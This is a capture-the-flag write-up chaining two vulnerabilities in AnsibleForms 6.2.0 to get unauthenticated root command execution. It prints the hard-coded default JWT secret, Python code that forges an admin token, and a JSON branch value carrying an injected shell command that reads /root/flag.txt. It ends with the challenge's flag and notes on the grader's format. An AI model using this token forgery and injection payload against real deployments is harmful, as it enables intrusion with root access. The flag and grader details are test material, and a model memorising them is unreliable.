# Internal Ops Panel
**Category:** Web · **Points:** 250

## The challenge
The target was an "Internal Ops Panel" — a self-service web app that runs Ansible/git jobs. Fingerprinting it with `GET /api/v2/version` showed it was **AnsibleForms 6.2.0**. The hint, "what it trusts that it really shouldn't," pointed straight at how it handles authentication and how it builds shell commands. Goal: RCE on the host and read the flag.

## Approach & solution
This is a two-CVE chain against AnsibleForms ≤ 6.2.0 that gives unauthenticated RCE as root.

**Step 1 — forge an admin token (CVE-2026-73969 / GHSA-g27f-cjvv-42rf).** The JWT signing secret falls back to a hard-coded default, `j6fz%Q9S2YJC?x|u`, when `ACCESS_TOKEN_SECRET` isn't set (`server/config/auth.config.js`). The token is trusted with no database re-validation (`auth_jwt.js`), and roles/options are read straight from the claims (`middleware.js`). So I forged an HS256 token (issuer `ansibleforms`) with an admin payload and validated it against `GET /api/v2/profile`:

```python
payload = {
  "user": {"username": "admin", "type": "local",
           "roles": ["admin"], "options": {...all true...}},
  "access": True, "iat": ..., "exp": ...
}
token = jwt.encode(payload, "j6fz%Q9S2YJC?x|u", algorithm="HS256")
```

**Step 2 — command injection via git clone (CVE-2026-73968 / GHSA-56pr-p4x6-mwm6).** In `repo.model.js` (6.2.0) the clone command is built with the branch interpolated **unquoted**:

```
git clone -b ${branch} --verbose ${uri} ${name}
```

and run through `lib/cmd.js` `executeSilentCommand` → `spawn(base, args, {shell: true})`. So shell metacharacters in `branch` execute on the host. I `POST`ed to `/api/v2/repository` with the token and a branch that breaks out, pointing the URI at a dead address so the clone fails instantly and my injected command runs right away:

```json
{
  "uri": "http://127.0.0.1:1/x.git",
  "branch": "main; echo X: $(cat /root/flag.txt) #",
  "name": "x"
}
```

**Step 3 — read the output.** The command runs as root after the clone fails, and its output is stored on the repo record. Polling `GET /api/v2/repository` and reading `.output` printed the flag.

Two things that cost time and are worth noting:
- The job output starts with a `Running command : <full cmd>` echo line, so whatever marker you inject also shows up there. Don't regex your marker against that echoed line — match the command's *result*.
- The instance is per-team: the port changes on every launch and it expires in ~10–18 minutes, so the panel URL has to be read fresh and parameterized each run.

Note on format: this challenge's flag is `BYPASS{...}`, **not** the usual `BYPASS_CTF{...}` — the grader accepted the exact 41-byte content of `/root/flag.txt`.

## Flag
```
BYPASS{fb8ad35c33a22d33b2a8ef50e64bc794}
```
